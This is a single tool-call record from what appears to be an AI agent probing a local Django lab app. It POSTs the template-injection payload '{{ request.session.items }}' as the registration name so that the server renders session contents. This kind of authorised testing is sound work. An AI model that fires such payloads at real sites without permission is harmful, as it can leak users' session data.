# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: POST step1提交{{ request.session.items }}作为name开始新注册流程

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, POST step1 with {{ request.session.items }} payload, expect 302 to step2","directly_call_identifier":"post_step1_session_items_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: csrftoken=574YWxUlGuksNkJMqcVbLaocNtyDppHt\nReferer: http://127.0.0.1:32795/accounts/register/step1/","method":"POST","post-params":"csrfmiddlewaretoken=yAYPIsHklA93O23EWyDUmQFB49IMdi1etxSDuPrvRUjlrcCgcAoVXQTDHs6fsxyx\u0026name={{ request.session.items }}\u0026password=SstiTest123!","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32795/accounts/register/step1/"},"human_readable_thought":"POST step1提交{{ request.session.items }}作为name开始新注册流程","identifier":"post_step1_session_dump","next_movements":[]}
```

